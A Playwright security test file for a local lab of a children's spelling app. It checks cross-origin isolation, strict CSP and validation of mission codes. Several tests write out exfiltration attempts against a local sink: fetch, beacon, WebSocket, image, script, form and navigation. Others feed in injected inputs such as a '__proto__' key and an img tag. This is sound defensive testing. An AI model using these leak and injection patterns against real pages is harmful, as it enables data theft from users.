const {test,expect}=require('@playwright/test');
const {start}=require('../tools/nal-origin-lab/server.cjs');
async function readMarker(page){return page.evaluate(()=>new Promise((resolve,reject)=>{const rq=indexedDB.open('noki-origin-fixture-sentinel',1);rq.onerror=reject;rq.onupgradeneeded=()=>rq.result.createObjectStore('marker');rq.onsuccess=()=>{const db=rq.result,tx=db.transaction('marker'),get=tx.objectStore('marker').get('canary');get.onsuccess=()=>resolve(get.result??null);tx.oncomplete=()=>db.close();tx.onabort=reject}}))}
let lab;
test.beforeEach(async()=>{lab=await start()});
test.afterEach(async()=>{await lab?.close();lab=null});
async function openParent(page){const response=await page.goto(lab.parentUrl);await expect(page.locator('#ready')).toHaveText('Marqueur de test prêt');return response}

test('origine distincte : stockage DOM/IDB inaccessible, absence de CORS et COOP/frame-ancestors',async({page,context})=>{
 const resp=await openParent(page),marker=await page.locator('#sentinel').textContent();expect(marker).toMatch(/^FICTIF-/);
 expect(resp.headers()['cross-origin-opener-policy']).toBe('same-origin');expect(resp.headers()['cross-origin-resource-policy']).toBe('same-origin');expect(resp.headers()['content-security-policy']).toContain("frame-ancestors 'none'");expect(resp.headers()['access-control-allow-origin']).toBeUndefined();
 const parentData=await page.evaluate(async()=>({marker:localStorage.getItem('noki-origin-fixture-sentinel'),stores:(await indexedDB.databases()).map(x=>x.name)}));expect(parentData.marker).toBe(marker);expect(parentData.stores).toContain('noki-origin-fixture-sentinel');
 const attacker=await context.newPage();await attacker.goto(lab.adventurerUrl+'/attacker');expect(new URL(attacker.url()).origin).not.toBe(new URL(page.url()).origin);
 const isolated=await attacker.evaluate(async parentUrl=>{
  const marker=localStorage.getItem('noki-origin-fixture-sentinel'),stores=(await indexedDB.databases()).map(x=>x.name);
  let cors=false;try{await fetch(parentUrl);cors=true}catch{}
  let noCorsType='blocked',noCorsText='';try{const opaque=await fetch(parentUrl,{mode:'no-cors'});noCorsType=opaque.type;noCorsText=await opaque.text()}catch{}
  const frame=document.createElement('iframe');frame.src=parentUrl;document.body.append(frame);await new Promise(r=>{frame.addEventListener('load',r,{once:true});setTimeout(r,1500)});
  let frameAccess=false;try{frameAccess=Boolean(frame.contentWindow.document.body.textContent)}catch{}
  return {marker,stores,cors,noCorsType,noCorsText,frameAccess};
 },lab.parentUrl);
 expect(isolated.marker).toBeNull();expect(isolated.stores).not.toContain('noki-origin-fixture-sentinel');expect(isolated.cors).toBe(false);expect(['opaque','blocked']).toContain(isolated.noCorsType);expect(isolated.noCorsText).toBe('');expect(isolated.frameAccess).toBe(false);
 // A same-named database is a separate object on the attacker origin.
 expect(await readMarker(attacker)).toBeNull();expect(await readMarker(page)).toBe(marker);
 // The Parent refuses framing, independently of any policy on attacker origin.
 expect(attacker.frames().some(f=>f.url().startsWith('chrome-error:'))).toBe(true);
 const popupPromise=attacker.waitForEvent('popup');await attacker.evaluate(url=>{window.foreign=window.open(url,'_blank')},lab.parentUrl);const popup=await popupPromise;await expect(popup.locator('#ready')).toHaveText('Marqueur de test prêt');
 expect(await popup.evaluate(()=>window.opener===null)).toBe(true);expect(await attacker.evaluate(()=>window.foreign.closed)).toBe(true);
 expect(await popup.locator('#sentinel').textContent()).toBe(marker);
});

test('CSP stricte : tentatives sortantes fetch/beacon/WebSocket/image/script/form, eval et script inline bloquées',async({page})=>{
 const response=await openParent(page),headers=response.headers(),marker=await page.locator('#sentinel').textContent();
 const csp=headers['content-security-policy'];expect(csp).toContain("connect-src 'none'");expect(csp).not.toContain('unsafe-inline');expect(csp).not.toContain('unsafe-eval');expect(csp.match(/'sha256-[^']+'/g)).toHaveLength(4);
 const before=lab.adventurerRequests.length;
 const result=await page.evaluate(async({target,marker})=>{
  const violations=[];window.testCSPViolations=violations;document.addEventListener('securitypolicyviolation',e=>violations.push(e.effectiveDirective));
  const exfil=target+'/sink?probe='+encodeURIComponent(marker);
  let fetchOk=true;try{await fetch(exfil,{mode:'no-cors'})}catch{fetchOk=false}
  try{navigator.sendBeacon(exfil,marker)}catch{}
  try{const ws=new WebSocket(exfil.replace(/^http/,'ws'));ws.onerror=()=>{};ws.onopen=()=>ws.send(marker)}catch{}
  const img=new Image();img.src=exfil;document.body.append(img);
  const remote=document.createElement('script');remote.src=exfil;document.body.append(remote);
  const inline=document.createElement('script');inline.textContent='window.testUnexpectedInline=true';document.body.append(inline);
  const form=document.createElement('form');form.method='POST';form.action=exfil;const input=document.createElement('input');input.name='marker';input.value=marker;form.append(input);document.body.append(form);form.submit();
  await new Promise(r=>setTimeout(r,350));return {fetchOk,inline:window.testUnexpectedInline===true,violations};
 },{target:lab.adventurerUrl,marker});
 expect(result.fetchOk).toBe(false);expect(result.inline).toBe(false);
 for(const directive of ['connect-src','img-src','script-src-elem','form-action'])expect(result.violations).toContain(directive);
 // DevTools evaluate normally bypasses the CSP eval restriction; explicitly disable that bypass.
 const cdp=await page.context().newCDPSession(page);const resultEval=await cdp.send('Runtime.evaluate',{expression:"(()=>{try{new Function('return 1')();return true}catch{return false}})()",allowUnsafeEvalBlockedByCSP:false,returnByValue:true});await cdp.detach();expect(resultEval.result.value).toBe(false);
 await expect.poll(()=>page.evaluate(()=>window.testCSPViolations.includes('script-src'))).toBe(true);
 expect(lab.adventurerRequests.slice(before)).toEqual([]);expect(new URL(page.url()).origin).toBe(lab.parentUrl);
 // Test the limit honestly: top-level scripted navigation is not constrained
 // by this CSP. Only the random synthetic canary is sent to our local sink.
 await Promise.all([page.waitForURL(/\/navigation-limit\?probe=/),page.evaluate(({target,marker})=>{location.href=target+'/navigation-limit?probe='+encodeURIComponent(marker)},{target:lab.adventurerUrl,marker})]);
 expect(lab.adventurerRequests.some(r=>r.url.includes('/navigation-limit?probe='+marker))).toBe(true);
});

test('transfert volontaire minimal : choix Parent, code canonique, validation Aventurier sans preuve ni stockage',async({page,context})=>{
 const outside=[],errors=[];context.on('request',r=>{if(![lab.parentUrl,lab.adventurerUrl].includes(new URL(r.url()).origin))outside.push(r.url())});page.on('pageerror',e=>errors.push(String(e)));
 await openParent(page);const marker=await page.locator('#sentinel').textContent();
 const game=await context.newPage();game.on('pageerror',e=>errors.push(String(e)));await game.goto(lab.adventurerUrl);
 await page.locator('#approve').click();await expect(page.locator('#descriptor')).toHaveValue('');
 const beforeParent=lab.parentRequests.length,beforeGame=lab.adventurerRequests.length;
 for(const [skill,label] of [['orthographe.homophones.a-a','Distinguer a et à'],['orthographe.homophones.et-est','Distinguer et et est']]){
  await page.locator('#skill').selectOption(skill);await page.locator('#confirm').check();await page.locator('#approve').click();
  const text=await page.locator('#descriptor').inputValue(),data=JSON.parse(text);
  expect(data).toEqual({schema:'noki.fixture-mission',version:1,skillId:skill,templateId:'homophone-in-context'});expect(text).not.toContain(marker);expect(text).not.toMatch(/2026|parent-manual|dictation|possible_error|quantity|batchId/);
  await game.locator('#mission-input').fill(text);await game.locator('#accept').click();await expect(game.locator('#mission-status')).toHaveText('Activité fictive proposée : '+label);await expect(game.locator('#mission-input')).toHaveValue('');
  await page.locator('#remove').click();await expect(page.locator('#descriptor')).toHaveValue('');
 }
 // No direct communication, navigation or network exchange after either page loads.
 expect(lab.parentRequests.slice(beforeParent)).toEqual([]);expect(lab.adventurerRequests.slice(beforeGame)).toEqual([]);
 expect(await game.evaluate(()=>({storage:Object.entries(localStorage),session:Object.entries(sessionStorage)}))).toEqual({storage:[],session:[]});
 await game.reload();await expect(game.locator('#mission-status')).toHaveText('Aucune activité proposée.');expect(errors).toEqual([]);expect(outside).toEqual([]);
});

test('codes invalides et injectés refusés sans écho du canari ni stockage ou preuve',async({page,context})=>{
 await openParent(page);const marker=await page.locator('#sentinel').textContent(),game=await context.newPage();await game.goto(lab.adventurerUrl);
 const good={schema:'noki.fixture-mission',version:1,skillId:'orthographe.homophones.a-a',templateId:'homophone-in-context'},valid=JSON.stringify(good);
 // A canonical code typed by anyone is deliberately NOT authenticated. It
 // exposes only a generic proposed activity, never proof, points, or approval.
 await game.locator('#mission-input').fill(valid);await game.locator('#accept').click();await expect(game.locator('#mission-status')).toHaveText('Activité fictive proposée : Distinguer a et à');
 await expect(page.locator('#descriptor')).toHaveValue('');
 const invalid=[JSON.stringify({...good,sourceText:marker}),JSON.stringify({...good,schoolDate:'2026-01-02'}),JSON.stringify({...good,secret:marker}),JSON.stringify({...good,result:'mastered'}),JSON.stringify({...good,skillId:'orthographe.homophones.son-sont'}),JSON.stringify({...good,templateId:'new'}),JSON.stringify({...good,version:2}),valid.replace('"version":1','"version":1,"version":1'),valid.replace('"schema"','"__proto__"'),JSON.stringify({version:1,...good}),`${valid} ${marker}`,marker.repeat(30),`<img src="${lab.parentUrl}/${marker}">`];
 const before=lab.adventurerRequests.length;
 for(const code of invalid){await game.locator('#mission-input').evaluate((input,value)=>{input.value=value},code);await game.locator('#accept').click();await expect(game.locator('#mission-status')).toHaveText('Code non reconnu. Aucune activité proposée.');await expect(game.locator('#mission-input')).toHaveValue('');expect(await game.locator('body').textContent()).not.toContain(marker)}
 expect(lab.adventurerRequests.slice(before)).toEqual([]);expect(await game.evaluate(()=>Object.entries(localStorage))).toEqual([]);
 // The Parent-side descriptor refuses a missing or unconfirmed journal.
 expect(await page.evaluate(()=>NokiOriginDescriptor.fromApprovedJournal(AcademyParentJournal.empty(),'orthographe.homophones.a-a',true))).toEqual({ok:false,code:'descriptor'});
});
